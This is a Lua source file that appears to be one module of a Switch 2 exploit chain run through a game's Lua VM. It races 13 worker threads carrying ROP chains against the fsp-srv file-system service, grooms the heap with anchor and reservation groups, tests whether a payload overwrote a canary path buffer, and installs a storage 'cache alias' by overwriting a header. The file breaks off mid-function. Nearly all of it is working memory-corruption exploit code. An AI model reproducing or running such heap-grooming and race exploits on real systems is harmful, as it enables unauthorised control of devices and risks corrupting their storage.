-- s2_wave.lua — Payload Configuration, Wave Analysis, Campaign Loop & Alias Installer
-- Target: Switch 2 (Ounce) — Seedsow Lullaby (Artemis Lua 5.1 VM)
-- Split from s2_race.lua to stay under the 32,768-byte http.lua PUT /save upload cap.

local P  = require("s2_prim")
local FS = require("s2_fs")

local GUARD = nil
pcall(function() GUARD = require("s2_guard") end)
local SEED = nil
pcall(function() SEED = require("s2_seed") end)
local FREEZE = nil
pcall(function() FREEZE = require("s2_freeze") end)
local WAVE = require("s2_wavecore")

local math_abs   = math.abs
local str_sub    = string.sub
local str_format = string.format

local W = {}

local function prog(tag, msg)
    if not _G.S2_PROGRESS_FILE then return end
    pcall(function()
        local f = io.open(_G.S2_PROGRESS_FILE, "a")
        if f then f:write(str_format("%s %s\n", tag, tostring(msg))); f:close() end
    end)
end

-- Open the wave's 59-object reservation group with the CivSwitchFS "Ultima
-- Fury" anchor: a second 59-object group opened just before the wave's group
-- and held through the wave (closed after the wave's analysis). The anchor
-- occupies the small free span the wave's group would otherwise carve (a
-- 4-page block leaves a 1-page remainder above the wave's slab, which merges
-- with the freed slab at release and turns the run below the canary path
-- buffer into 4 pages), so the wave's group's slab comes from a larger free
-- block and the canary path buffer's span lands right above it. Holding the
-- anchor through the wave keeps its block out of the free list while the
-- canary path buffer is allocated, so the buffer takes the remainder directly
-- above the wave's group's slab. The anchor is held during the wave, so the
-- wave's before/held baselines and the post-wave counters both include it and
-- the exact accounting still settles to zero.
local function open_wave_group(rt, fs, setup, config)
    local anchor = nil
    if config.ANCHOR_GROUP then
        anchor = fs.open_reservation_group(setup.handles.rootSession, setup.pktBuf, 59)
        if not anchor.ok then
            return {ok = false, error = "anchor: " .. tostring(anchor.error)}
        end
    end
    local group = fs.open_reservation_group(setup.handles.rootSession, setup.pktBuf, 59)
    if not group.ok then
        if anchor then fs.close_reservation_group(anchor, true, setup.pktBuf) end
        return group
    end
    group.anchor = anchor
    return group
end

function W.attach(M)
    -- 4. Wave Result Analysis
    -- ---------------------------------------------------------------------------
    function M.analyze_wave(rt, fs, setup, config, profile, wave, group, create_pin_this_wave, state)
        local workers = setup.waveData.workers
        local gates   = setup.gates
        local REQ     = setup.REQ

        -- 1. Collect spans
        local spans = {}
        local span_by_name = {}
        for i = 1, 13 do
            local w = workers[i]
            local t_pre  = WAVE.read_logical_result(rt, w, w.send_li - 1)
            local t_post = WAVE.read_logical_result(rt, w, w.send_li + 1)
            if t_pre and t_post then
                local s = {name = config.roleLabels[i], start = t_pre, ["end"] = t_post}
                spans[#spans + 1] = s
                span_by_name[s.name] = s
            end
        end
        local trig_span = span_by_name["trigger"]

        -- 2. Qualify overlap
        local shape_missing = {}
        local through_set = {}
        for _, r in ipairs(config.throughRoles) do through_set[r] = true end
        if trig_span then
            for _, rname in ipairs(config.overlapRoles) do
                local sp = span_by_name[rname]
                local ok = false
                if sp and sp.start < trig_span.start then
                    if through_set[rname] then
                        ok = (trig_span["end"] < sp["end"])
                    else
                        ok = (trig_span.start < sp["end"])
                    end
                end
                if not ok then shape_missing[#shape_missing + 1] = rname end
            end
        else
            for _, rname in ipairs(config.overlapRoles) do shape_missing[#shape_missing + 1] = rname end
        end
        local shape_count = #config.overlapRoles - #shape_missing
        local hole_span   = span_by_name["bottleneck"]
        local guard1_span = span_by_name["guard1"]
        local margin_us   = (hole_span and guard1_span) and rt.ticks_to_us(hole_span["end"] - guard1_span.start) or nil

        -- 3. Guard flags
        local scv = rt.rd_u32(gates.sampledCompleted)
        local sev = rt.rd_u32(gates.sampledEarlyHole)
        local ssv = rt.rd_u32(gates.spacingDecision)
        local trigger_aborted = (scv ~= 0 or sev ~= 0 or ssv ~= 0)

        local protected_ids = {0, 2, 3, 4, 5, 6, 7, 8, 10, 11}
        local protected_done = 0
        for _, rid in ipairs(protected_ids) do
            if rt.rd_u8(gates.roleDoneFlags + rid) ~= 0 then
                protected_done = protected_done + 1
            end
        end

        -- 4. Pin, clear, pre-release replies on W9 (workers[10])
        local w9 = workers[10]
        local pin_send_rc   = WAVE.read_logical_result(rt, w9, setup.waveData.pinLogicalIdx)
        local clear_send_rc = WAVE.read_logical_result(rt, w9, setup.waveData.clearLogicalIdx)
        local pre_send_rc   = WAVE.read_logical_result(rt, w9, setup.waveData.preLogicalIdx)

        local pin_reply = (pin_send_rc == 0)
            and P.parse_response(rt.rd(setup.pinPkt, 256))
            or {result = 0xFFFFFFFF, moves = {}, copies = {}}
        local pin_shape_ok = (pin_reply.result == 0) and
            (not create_pin_this_wave or (#pin_reply.copies == 0 and #pin_reply.moves == 1))
        if create_pin_this_wave and pin_shape_ok then
            state.pinHandle = pin_reply.moves[1]
            setup.handles.pinHandle = state.pinHandle
        elseif create_pin_this_wave and not pin_shape_ok then
            for _, h in ipairs(pin_reply.moves) do rt.close_handle(h) end
            for _, h in ipairs(pin_reply.copies) do rt.close_handle(h) end
        end

        local clear_reply = (clear_send_rc == 0)
            and P.parse_response(rt.rd(setup.clearPkt, 256))
            or {result = 0xFFFFFFFF}
        local pre_reply = (pre_send_rc == 0)
            and P.parse_response(rt.rd(setup.prePkt, 256))
            or {result = 0xFFFFFFFF}

        local pre_stats5 = nil
        if pre_reply.result == 0 and #pre_reply.data >= 48 then
            pre_stats5 = P.u64(pre_reply.data, 5 * 8)
        end
        local after_stats = fs.read_free_counters(setup.handles.rootSession, setup.pktBuf)
        local pre_release_used = (group.held and pre_stats5) and (group.held[6] - pre_stats5) or nil

        local pin_persistent_bytes = (create_pin_this_wave and after_stats and group.before)
            and (group.before[6] - after_stats[6]) or 0
        if create_pin_this_wave and not config.PINNING_ALLOCATION_BYTES then
            if pin_persistent_bytes >= 0x400 and pin_persistent_bytes <= 0x40000 then
                config.PINNING_ALLOCATION_BYTES = pin_persistent_bytes
            end
        end
        local expected_pin_bytes = config.PINNING_ALLOCATION_BYTES or 7440
        local pin_cost_ok = (not create_pin_this_wave) or (pin_persistent_bytes == expected_pin_bytes)
        local restored = false
        if after_stats and group.before then
            local diff = math_abs(after_stats[6] + (create_pin_this_wave and expected_pin_bytes or 0) - group.before[6])
            restored = (diff <= config.HEAP_JITTER_BYTES)
        end

        -- Exact accounting (Phase 1): settled and exactly equal, not "within jitter".
        -- A tolerated drift can hide a real allocation, and a real allocation is what
        -- makes the next wave land somewhere else.
        local accounting = nil
        if GUARD and config.EXACT_ACCOUNTING then
            local acc, exact_ok = GUARD.exact_restore(setup, config,
                group.before and group.before[6] or nil, create_pin_this_wave,
                expected_pin_bytes)
            accounting = acc
            if exact_ok ~= nil then restored = exact_ok end
        end

        -- 5. Role send codes & CMIF results
        local send_codes = {}
        local transport_ok = 0
        for i = 1, 13 do
            local sc = WAVE.read_logical_result(rt, workers[i], workers[i].send_li)
            send_codes[i] = sc
            if sc == 0 then transport_ok = transport_ok + 1 end
        end

        -- Native accounting checks executed inside the trigger worker's ROP
        -- chain (see s2_wavecore.build_native_check_steps). anyBad == 1 means
        -- the trigger blanked its own payload before sending.
        local native_check = WAVE.read_native_check(rt, setup)
        local native_ok = (not config.NATIVE_ACCOUNTING) or
            (native_check == nil) or (native_check.anyBad == 0)

        local function result_at(idx1)
            if send_codes[idx1] ~= 0 then return 0xFFFFFFFF, nil end
            local rep = P.parse_response(rt.rd(REQ[idx1], 256))
            return rep.result, rep
        end

        local commit_res = result_at(1)
        local read_res   = result_at(2)
        local tail_ok    = true
        for i = 3, 6 do
            local tr = result_at(i)
            if tr == 0xFFFFFFFF or (tr % 0x400000) ~= 0x00320002 then tail_ok = false end
        end
        local canary_res, canary_rep = result_at(7)
        local canary_type = (canary_res == 0 and canary_rep and #canary_rep.data >= 4)
            and P.u32(canary_rep.data, 0) or -1
        local filler0_res = result_at(8)
        local filler1_res = result_at(9)
        local guard0_res  = result_at(11)
        local guard1_res  = result_at(12)
        local trigger_res, trigger_rep = result_at(13)
        local trigger_type = (trigger_res == 0 and trigger_rep and #trigger_rep.data >= 4)
            and P.u32(trigger_rep.data, 0) or -1

        -- A payload-carrying wave whose canary came back with an error type
        -- (neither healthy 1 nor flipped 0) may have written its path across
        -- the canary path buffer: fsp-srv can be corrupted and the next FS
        -- IPC is the one that hangs. Skip the health probe and let the caller
        -- stop and tell the operator to reboot instead of freezing the console.
        local is_pos_profile = (profile == "positive" or str_sub(profile, 1, 5) == "cache")
        local health_ipc_safe = not (is_pos_profile and (not trigger_aborted) and native_ok and
                                     canary_type ~= 0 and canary_type ~= 1)
        local post_healthy = false
        if health_ipc_safe then
            local health = fs.ipc_get_entry_type(setup.handles.savedHandle, setup.canaryPath)
            post_healthy = (health.transport == 0 and health.result == 0 and health.type == 1)
        end

        -- Pin window check
        local canary_start = WAVE.read_logical_result(rt, workers[7], workers[7].send_li - 1)
        local canary_end   = WAVE.read_logical_result(rt, workers[7], workers[7].send_li + 1)
        local pin_start    = WAVE.read_logical_result(rt, w9, setup.waveData.pinLogicalIdx - 1)
        local pin_end      = WAVE.read_logical_result(rt, w9, setup.waveData.pinLogicalIdx + 1)
        local pin_window_ok = true
        if create_pin_this_wave then
            pin_window_ok = (canary_start ~= nil and canary_end ~= nil and pin_start ~= nil and pin_end ~= nil and
                             canary_start < pin_start and pin_end < canary_end)
            state.pinFirstWaveQualified = (pin_shape_ok and pin_window_ok and pin_cost_ok and restored)
        end

        local changed_paths = {}
        if canary_res ~= 0 or canary_type ~= 1 then changed_paths[#changed_paths + 1] = "canary" end
        if (filler0_res % 0x400000) ~= 0x202 then changed_paths[#changed_paths + 1] = "filler0" end
        if (filler1_res % 0x400000) ~= 0x202 then changed_paths[#changed_paths + 1] = "filler1" end
        if (guard0_res % 0x400000) ~= 0x202 then changed_paths[#changed_paths + 1] = "guard0" end
        if (guard1_res % 0x400000) ~= 0x202 then changed_paths[#changed_paths + 1] = "guard1" end

        local function filler_ok(r)
            local c = r % 0x400000
            return c == 0x202 or (is_pos_profile and c == 0x2EEA02)
        end
        local paths_expected = filler_ok(filler0_res) and filler_ok(filler1_res) and
                               ((guard0_res % 0x400000) == 0x202) and ((guard1_res % 0x400000) == 0x202)

        local release_sent = (send_codes[10] == 0)
        -- Replay safety taxonomy.
        --   preWaveSafe : a guard flag blanked the trigger payload before its IPC left
        --                 the worker, so no path string ever reached FS. Provably no write.
        --   controlsClean: the payload was real but every control path returned its
        --                 ordinary result and the canary is healthy. Strong evidence of
        --                 no write, but not a proof.
        --   wroteThroughAlias: at least one path changed, so a write reached the alias.
        local native_aborted = (native_check ~= nil and native_check.anyBad == 1)
        local pre_wave_safe = (trigger_aborted == true) or native_aborted
        local wrote_through_alias = (not pre_wave_safe) and (#changed_paths > 0)
        local controls_clean = (not pre_wave_safe) and (#changed_paths == 0) and
            paths_expected and post_healthy and (commit_res == 0) and (read_res == 0)

        -- Extract role timings relative to trigger start for auto-retuning
        local role_timings = {}
        if trig_span then
            for _, sp in ipairs(spans) do
                role_timings[sp.name] = {
                    relStartUs = rt.ticks_to_us(sp.start - trig_span.start),
                    relEndUs   = rt.ticks_to_us(sp["end"] - trig_span.start),
                    durationUs = rt.ticks_to_us(sp["end"] - sp.start)
                }
            end
        end

        -- CivSwitchFS dose accounting: the guards still in flight at the
        -- trigger's start (relStartUs < 0 < relEndUs). A guard that starts
        -- after the trigger never queued its rename, and a guard that ended
        -- before it had already freed its chunks: both under-deliver the aim
        -- without failing any other gate.
        local guard_labels = config.GUARD_ROLES or {"guard0", "guard1"}
        local dose_live, dose_late, dose_gone, dose_unknown = {}, {}, {}, {}
        for _, label in ipairs(guard_labels) do
            local t = role_timings[label]
            if not t then
                dose_unknown[#dose_unknown + 1] = label
            elseif t.relStartUs >= 0 then
                dose_late[#dose_late + 1] = label
            elseif t.relEndUs <= 0 then
                dose_gone[#dose_gone + 1] = label
            else
                dose_live[#dose_live + 1] = label
            end
        end
        local dose_complete = (#dose_live == #guard_labels)
        local dose = {
            guardCount = #guard_labels,
            liveCount = #dose_live,
            live = dose_live, late = dose_late, gone = dose_gone, unknown = dose_unknown,
            complete = dose_complete,
        }

        local window_ok = (group.reserved == 59 and #group.failures == 0 and group.outer ~= 0 and
                           wave.done == 13 and transport_ok == 13 and wave.joined == 13 and
                           protected_done == 10 and release_sent and wave.signalResult == 0 and
                           trig_span ~= nil and shape_count == 10 and dose_complete and
                           margin_us ~= nil and margin_us >= 300 and
                           not trigger_aborted and native_ok and tail_ok and commit_res == 0 and read_res == 0 and
                           paths_expected and pin_shape_ok and clear_reply.result == 0 and
                           pre_reply.result == 0 and restored and pin_cost_ok and
                           (not create_pin_this_wave or pin_window_ok) and state.pinFirstWaveQualified and
                           pre_release_used ~= nil and pre_release_used >= config.WINDOW_MINIMUM_CACHE_HELD)

        local selected_marker = (trigger_res == 0 and trigger_type == 1)
        local observed_redirect = (canary_res == 0 and canary_type == 0 and #changed_paths == 1 and changed_paths[1] == "canary")
        local trigger_canonical = trigger_res % 0x400000

        local rejections = {}
        if shape_count ~= 10 then rejections[#rejections + 1] = "shape-10" end
        if not dose_complete then rejections[#rejections + 1] = "dose" end
        if not margin_us or margin_us < 300 then rejections[#rejections + 1] = "margin>=300" end
        if trigger_aborted then rejections[#rejections + 1] = "no-abort" end
        if not native_ok then rejections[#rejections + 1] = "native-accounting" end
        if not pre_release_used or pre_release_used < config.WINDOW_MINIMUM_CACHE_HELD then rejections[#rejections + 1] = "pre-release" end

        return {
            window                 = window_ok,
            preWaveSafe            = pre_wave_safe,
            controlsClean          = controls_clean,
            wroteThroughAlias      = wrote_through_alias,
            accounting             = accounting,
            nativeAccounting       = native_check,
            shape                  = shape_count,
            shapeMissing           = shape_missing,
            dose                   = dose,
            marginUs               = margin_us,
            rejections             = rejections,
            roleTimings            = role_timings,
            preReleaseUsed         = pre_release_used,
            canaryResult           = canary_res,
            canaryType             = canary_type,
            sendCodes              = send_codes,
            triggerResult          = trigger_res,
            triggerCanonical       = trigger_canonical,
            triggerAborted         = trigger_aborted,
            changedPaths           = changed_paths,
            releaseWasSent         = release_sent,
            postHealthy            = post_healthy,
            healthProbeSkipped     = not health_ipc_safe,
            canaryRedirect         = (profile == "positive" and window_ok and observed_redirect and post_healthy),
            extentQualified        = (profile == "extent-present" and window_ok and selected_marker and canary_res == 0 and canary_type == 1 and post_healthy),
            negativeControl        = (profile == "negative" and window_ok and not trigger_aborted and trigger_canonical == 0x2EEC02 and canary_res == 0 and canary_type == 1 and post_healthy),
            abortControl           = (trigger_aborted and scv == 1 and trigger_canonical == setup.abortControlCanonical and canary_res == 0 and canary_type == 1 and post_healthy),
            abortHoleControl       = (trigger_aborted and sev == 1 and ssv == 1 and trigger_canonical == setup.abortControlCanonical and canary_res == 0 and canary_type == 1 and post_healthy),
        }
    end

    -- ---------------------------------------------------------------------------
    -- 5. Control & Positive Canary Wave Loop + 7-Step Cache Alias Installation
    -- ---------------------------------------------------------------------------
    function M.run_control_wave_loop(rt, fs, setup, config, log_fn, should_stop)
        local function log(msg) if log_fn then log_fn(msg) end end

        local dirty_write_buf = rt.alloc_page(config.DIRTY_FILE_SIZE + 0x2000)
        rt.memset(dirty_write_buf, 0x66, config.DIRTY_FILE_SIZE)
        local dirty_write_pkt = rt.alloc_page(0x2000)

        local state = {
            pinHandle             = setup.handles.pinHandle or 0,
            pinFirstWaveQualified = false,
            canaryQualified       = false,
            workerStateSafe       = true,
            wavesStarted          = 0,
            wavesJoined           = 0,
            waveRecords           = {},
            positiveRecords       = {},
            positiveWindows       = 0,
            positiveMarkerIndex   = 1,
        }
        local next_profile = "abort-control"

        local frozen = nil
        if FREEZE and config.FREEZE_GAME_THREADS then
            frozen = FREEZE.freeze(rt, log)
        end

        for attempt = 1, config.MAX_CONTROL_WAVES do
            if should_stop and should_stop() then break end
            if state.canaryQualified or (GUARD and GUARD.interfered(state)) then break end
            local profile = next_profile
            local tw0 = rt.now_ms()

            if not GUARD.write_dirty(rt, fs, setup, config, dirty_write_buf, dirty_write_pkt) then
                log(str_format("FAIL: W%02d dirty write", attempt))
                break
            end
            local tw1 = rt.now_ms()

            WAVE.reset_wave_state(rt, setup)
            if profile == "abort-control" then rt.wr_u32(setup.gates.completedFlag, 1) end
            if profile == "abort-hole-control" then rt.wr_u32(setup.gates.bottleneckFinished, 1) end
            if profile == "positive" and config.POSITIVE_MARKERS then
                local markers = config.POSITIVE_MARKERS
                local idx = state.positiveMarkerIndex or 1
                if idx > #markers then idx = #markers end
                config.POSITIVE_MARKER = markers[idx]
            end
            GUARD.configure_profile(rt, setup, config, profile)

            local group = open_wave_group(rt, fs, setup, config)
            if not group.ok then
                log(str_format("FAIL: W%02d reservation (%s)", attempt, tostring(group.error)))
                break
            end
            local tw2 = rt.now_ms()

            rt.wr(setup.REQ[10], P.domain_close_object(group.outer))
            rt.wr_u32(setup.gates.groupSessionSlot, group.session)
            local is_extent = (profile == "extent-absent" or profile == "extent-present")
            rt.wr_u32(setup.gates.triggerHandleSlot, is_extent and setup.handles.extentTriggerHandle or setup.handles.triggerHandle)

            local create_pin = (state.pinHandle == 0)
            rt.wr(setup.pinPkt, create_pin and setup.pinStr200 or setup.pinStr1009)
            WAVE.configure_native_gates(rt, setup, config, create_pin, group,
                state.expectedPreReleaseUsed)

            local wave = WAVE.execute_wave(rt, setup)
            if wave.created < 13 or wave.joined < 13 then
                fs.close_reservation_group(group, true, setup.pktBuf)
                if group.anchor then fs.close_reservation_group(group.anchor, true, setup.pktBuf) end
                state.workerStateSafe = wave.workerStateSafe
                log(str_format("FAIL: W%02d workers=%d/13 joined=%d/13", attempt, wave.created, wave.joined))
                break
            end
            local tw3 = rt.now_ms()
            state.wavesStarted = state.wavesStarted + 1
            state.wavesJoined  = state.wavesJoined + 1

            local wres = M.analyze_wave(rt, fs, setup, config, profile, wave, group, create_pin, state)
            if wres.healthProbeSkipped then
                log(str_format("Wave %02d [%s] can=%d: payload may have corrupted fsp-srv; skipping further FS IPC",
                    attempt, profile, wres.canaryType))
                state.workerStateSafe = false
                state.waveRecords[#state.waveRecords + 1] = {
                    wave = attempt, profile = profile, window = wres.window, shape = wres.shape,
                    canaryType = wres.canaryType, preWaveSafe = wres.preWaveSafe,
                    wroteThroughAlias = wres.wroteThroughAlias, postHealthy = false,
                    healthProbeSkipped = true, accounting = wres.accounting,
                }
                break
            end
            local tw4 = rt.now_ms()
            fs.close_reservation_group(group, not wres.releaseWasSent, setup.pktBuf)
            if _G.S2_PROGRESS_FILE then
                local tw5 = rt.now_ms()
                prog("WAVE", str_format("W%02d %s dirty=%d group=%d wave=%d analyze=%d close=%d",
                    attempt, profile, tw1 - tw0, tw2 - tw1, tw3 - tw2, tw4 - tw3, tw5 - tw4))
            end
            if group.anchor then
                fs.close_reservation_group(group.anchor, true, setup.pktBuf)
                group.anchor = nil
            end
            if wres.window and wres.preReleaseUsed then
                state.expectedPreReleaseUsed = wres.preReleaseUsed
            end
            state.lastNative = wres.nativeAccounting
            state.lastPin = wave.pin
            if wres.nativeAccounting then log(WAVE.format_native_check(wres.nativeAccounting)) end

            local rec = {
                wave = attempt, profile = profile, window = wres.window, shape = wres.shape,
                shapeMissing = wres.shapeMissing, dose = wres.dose, marginUs = wres.marginUs,
                rejections = wres.rejections, roleTimings = wres.roleTimings,
                preWaveSafe = wres.preWaveSafe,
                controlsClean = wres.controlsClean,
                wroteThroughAlias = wres.wroteThroughAlias,
                postHealthy = wres.postHealthy,
                canaryType = wres.canaryType,
                accounting = wres.accounting,
            }
            state.waveRecords[#state.waveRecords + 1] = rec
            if GUARD then
                GUARD.accumulate(state, wres.preWaveSafe, wres.wroteThroughAlias, wres.accounting)
            end
            if wres.accounting then
                local a = wres.accounting
                if a.expected == nil or a.delta == nil or a.delta ~= 0 or not a.stable then
                    log(str_format(
                        "  ACC[W%02d]: stable=%s free=%s expected=%s delta=%s",
                        attempt, tostring(a.stable), tostring(a.free),
                        tostring(a.expected), tostring(a.delta)))
                end
            end
            if profile == "positive" then
                state.positiveRecords[#state.positiveRecords + 1] = rec
                if wres.window then state.positiveWindows = state.positiveWindows + 1 end
            end

            local marker_text = ""
            if profile == "positive" and config.POSITIVE_MARKER then
                marker_text = str_format(" m=0x%x", config.POSITIVE_MARKER)
            end
            local dose_text = ""
            if wres.dose then
                dose_text = str_format(" dose=%d/%d", wres.dose.liveCount, wres.dose.guardCount)
            end
            log(str_format("Wave %02d [%s] win=%s shape=%d/10 margin=%s can=%d pre=%s alias=%s%s%s",
                attempt, profile, tostring(wres.window), wres.shape,
                wres.marginUs and str_format("%.0fus", wres.marginUs) or "NA", wres.canaryType,
                tostring(wres.preWaveSafe), tostring(wres.wroteThroughAlias), marker_text, dose_text))

            if profile == "abort-control" then
                if state.pinFirstWaveQualified and wres.abortControl then
                    next_profile = "abort-hole-control"
                else
                    if state.pinHandle ~= 0 then
                        rt.close_handle(state.pinHandle)
                        state.pinHandle, setup.handles.pinHandle = 0, 0
                    end
                    next_profile = "abort-control"
                end
            elseif profile == "abort-hole-control" then
                if wres.abortHoleControl then next_profile = "extent-absent" end
            elseif profile == "extent-absent" then
                next_profile = "extent-present"
            elseif profile == "extent-present" then
                if wres.extentQualified then next_profile = "negative" end
            elseif profile == "negative" then
                if wres.negativeControl then next_profile = "positive" end
            elseif profile == "positive" then
                if wres.canaryRedirect then state.canaryQualified = true
                elseif not wres.triggerAborted and wres.shape < 10 then
                    state.workerStateSafe = false; break
                elseif wres.window and wres.canaryType == 1 and config.POSITIVE_MARKERS then
                    -- Qualified wave, payload fired, canary still healthy: the
                    -- copy stopped below the canary path buffer, so the free run
                    -- is larger than this marker. Climb to the next rung.
                    local idx = state.positiveMarkerIndex or 1
                    if idx < #config.POSITIVE_MARKERS then
                        state.positiveMarkerIndex = idx + 1
                    end
                end
            end
        end

        if frozen then FREEZE.thaw(rt, frozen, log) end

        if not state.canaryQualified then
            FS.retune_wave_schedule(state, config, log)
        end

        state.dirtyWriteBuf = dirty_write_buf
        state.dirtyWritePkt = dirty_write_pkt
        return state
    end

    function M.prepare_and_install_alias(rt, fs, setup, config, campaign_state, log_fn, should_stop)
        local function log(msg) if log_fn then log_fn(msg) end end
        if not campaign_state.canaryQualified or not campaign_state.workerStateSafe then
            return {ok = false, aliasInstalled = false, failureReason = "canary-not-qualified"}
        end

        local frozen = nil
        if FREEZE and config.FREEZE_GAME_THREADS then
            frozen = FREEZE.freeze(rt, log)
        end
        local function done(res)
            if frozen then FREEZE.thaw(rt, frozen, log) frozen = nil end
            return res
        end

        local control_buf = rt.alloc_page(config.CONTROL_SIZE + 0x1000)
        rt.memset(control_buf, 0xA5, config.CONTROL_SIZE)
        local c_read = fs.ipc_storage_read(setup.handles.storageHandle, 0, config.CONTROL_SIZE, control_buf)
        if c_read.error ~= 0 then
            return done({ok = false, aliasInstalled = false, failureReason = "control-read-failed"})
        end
        local control_hex = P.hex(rt.rd(control_buf, 16))

        -- Reserve the 59-object group BEFORE opening candidate_handle so candidate_handle
        -- reuses the exact 0x5A0 canary slot above the reservation gap (probe-reserved-gap-seedsow.cjs:1144-1155)
        -- The CivSwitchFS anchor group is opened just before the init group and
        -- closed right after the candidate open, so the candidate's class-51
        -- array lands directly above the init group's slab (the anchor takes
        -- the small free span the init group would otherwise carve).
        -- A held anchor from an earlier sample kept the free run below its
        -- array at bin 3's front; close it before grooming a new candidate.
        if campaign_state.aliasAnchor then
            fs.close_reservation_group(campaign_state.aliasAnchor, true, setup.pktBuf)
            campaign_state.aliasAnchor = nil
        end
        local anchor = nil
        if config.ANCHOR_GROUP_ALIAS then
            anchor = fs.open_reservation_group(setup.handles.rootSession, setup.pktBuf, 59)
            if not anchor.ok then
                return done({ok = false, aliasInstalled = false, failureReason = "candidate-anchor-group-failed"})
            end
        end
        local init_group = fs.open_reservation_group(setup.handles.rootSession, setup.pktBuf, 59)
        if not init_group.ok then
            if anchor then fs.close_reservation_group(anchor, true, setup.pktBuf) end
            return done({ok = false, aliasInstalled = false, failureReason = "candidate-reserve-group-failed"})
        end

        local before_cand = fs.read_free_counters(setup.handles.rootSession, setup.pktBuf)
        local candidate_handle = fs.open_content_storage(setup.handles.rootSession)
        if candidate_handle == 0 then
            if anchor then fs.close_reservation_group(anchor, true, setup.pktBuf) end
            fs.close_reservation_group(init_group, true, setup.pktBuf)
            return done({ok = false, aliasInstalled = false, failureReason = "candidate-open-failed"})
        end
        setup.handles.candidateHandle = candidate_handle

        local prime_buf = rt.alloc_page(0x1000)
        rt.memset(prime_buf, 0xA5, 16)
        local p_read = fs.ipc_storage_read(candidate_handle, 0, 16, prime_buf)
        local prime_hex = (p_read.error == 0) and P.hex(rt.rd(prime_buf, 16)) or ""
        local after_cand = fs.read_free_counters(setup.handles.rootSession, setup.pktBuf)
        local alloc_cost = (before_cand and after_cand) and (before_cand[6] - after_cand[6]) or (config.PINNING_ALLOCATION_BYTES or 7440)
        -- The anchor is held through the copy waves (closed after the bucket
        -- loop), so the init group's before/held and the post-wave counters
        -- both include it: only the candidate's cost is adjusted out.
        if init_group.before and init_group.held then
            init_group.before[6] = init_group.before[6] - alloc_cost
            init_group.held[6]   = init_group.held[6] - alloc_cost
        end

        if prime_hex ~= control_hex then
            if anchor then fs.close_reservation_group(anchor, true, setup.pktBuf) end
            fs.close_reservation_group(init_group, true, setup.pktBuf)
            return done({
                ok = false,
                aliasInstalled = false,
                candidateHandle = candidate_handle,
                primeHex = prime_hex,
                aliasControlHex = "",
                failureReason = "candidate-prime-mismatch"
            })
        end
        log(str_format("BASELINE: OK candidate=0x%x alloc=%dB", candidate_handle, alloc_cost))

        -- Safe only when all 7 nul_writes steps succeeded (dirty == 0 at +0x11)
        local function restore_clean_alias()
            if SEED.invalidate_candidate(fs, candidate_handle, 0, config.STORAGE_SIZE or 0x40000000) ~= 0 then
                return false
            end
            rt.memset(prime_buf, 0xA5, 16)
            local rr = fs.ipc_storage_read(candidate_handle, 0, 16, prime_buf)
            return rr.error == 0 and P.hex(rt.rd(prime_buf, 16)) == prime_hex
        end

        local alias_buf       = rt.alloc_page(0x1000)
        local alias_installed = false
        local needs_retire    = false
        local total_waves     = 0
        local alias_ctrl_hex  = ""
        local alias_verdict   = nil
        local alias_miss      = nil
        campaign_state.pendingGroup = init_group

        local buckets = config.ALIAS_BUCKETS or {config.ALIAS_OFFSET}
        local tried = 0
        for _, off in ipairs(buckets) do
            if should_stop and should_stop() then break end
            if (off + config.CACHE_READ_SIZE) <= (config.STORAGE_SIZE or 0x40000000) then
                rt.memset(alias_buf, 0xA5, 16)
                local a_read = fs.ipc_storage_read(setup.handles.storageHandle, off, 16, alias_buf)
                local a_hex = (a_read.error == 0) and P.hex(rt.rd(alias_buf, 16)) or ""
                if a_hex ~= "" and a_hex ~= control_hex then
                    tried = tried + 1
                    M.set_alias_offset(config, off)
                    alias_ctrl_hex = a_hex
                    needs_retire = true
                    -- CivSwitchFS readback slots: slot 0 is the alias offset, slot 1
                    -- is the next descriptor (alias offset + CONTROL_SIZE), primed
                    -- with one 16-byte read before the copy so a copy that landed
                    -- one descriptor off shows a moved baseline.
                    local slot1_hex = nil
                    if (config.ALIAS_READBACK_SLOTS or 1) >= 2 then
                        rt.memset(alias_buf, 0xA5, 16)
                        local s1 = fs.ipc_storage_read(candidate_handle, off + config.CONTROL_SIZE, 16, alias_buf)
                        if s1.error == 0 then slot1_hex = P.hex(rt.rd(alias_buf, 16)) end
                    end
                    local copy_res = M.install_address_header(rt, fs, setup, config, campaign_state,
                        config.CACHE_ALIAS_PREFIX, "cache-alias", log_fn, should_stop)
                    total_waves = total_waves + (copy_res.wavesTotal or 0)
                    if not copy_res.ok or not campaign_state.workerStateSafe then
                        -- Partial header overwrite: do NOT call OperateRange(Invalidate); let cleanup retire via waves
                        alias_verdict, alias_miss = "unavailable", "state"
                        break
                    end
                    rt.memset(alias_buf, 0xA5, 16)
                    local v_read = fs.ipc_storage_read(candidate_handle, off, 16, alias_buf)
                    local obs_hex = (v_read.error == 0) and P.hex(rt.rd(alias_buf, 16)) or ""
                    local slot1_after = nil
                    if slot1_hex then
                        rt.memset(alias_buf, 0xA5, 16)
                        local s1b = fs.ipc_storage_read(candidate_handle, off + config.CONTROL_SIZE, 16, alias_buf)
                        if s1b.error == 0 then slot1_after = P.hex(rt.rd(alias_buf, 16)) end
                    end
                    local verdict, miss = "unavailable", "state"
                    if v_read.error ~= 0 or obs_hex == "" then
                        verdict, miss = "unavailable", "state"
                    elseif obs_hex == prime_hex then
                        verdict, miss = "aliased", "hit"
                    elseif slot1_hex and slot1_after == prime_hex then
                        verdict, miss = "displaced", "band"
                    elseif slot1_hex and slot1_after ~= slot1_hex then
                        verdict, miss = "displaced", "band"
                    elseif obs_hex == alias_ctrl_hex then
                        verdict, miss = "original", "total"
                    else
                        verdict, miss = "unexpected", "state"
                    end
                    alias_verdict, alias_miss = verdict, miss
                    log(str_format("ALIAS: readback=%s miss=%s slot0=%s slot1=%s",
                        verdict, miss, obs_hex, tostring(slot1_after)))
                    if verdict == "aliased" then
                        alias_installed = true
                        break
                    end
                    if verdict ~= "original" or miss ~= "total" then
                        -- displaced / unavailable / unexpected: stop instead of
                        -- firing the same shot into a heap the readback no longer trusts.
                        break
                    end
                    if tried >= 3 or not restore_clean_alias() then
                        break
                    end
                    needs_retire = false
                    log(str_format("ALIAS: bucket 0x%x missed (clean), rotating...", off))
                end
            end
        end

        if campaign_state.pendingGroup then
            fs.close_reservation_group(campaign_state.pendingGroup, true, setup.pktBuf)
            campaign_state.pendingGroup = nil
        end
        if anchor then
            if alias_installed then
                -- Hold the anchor through the survey and the promotion's copy
                -- waves: with its block still allocated the lowest free
                -- three-page span stays array - 0x3000, so every later wave
                -- group lands there and its copy reaches the array.
                campaign_state.aliasAnchor = anchor
            else
                fs.close_reservation_group(anchor, true, setup.pktBuf)
            end
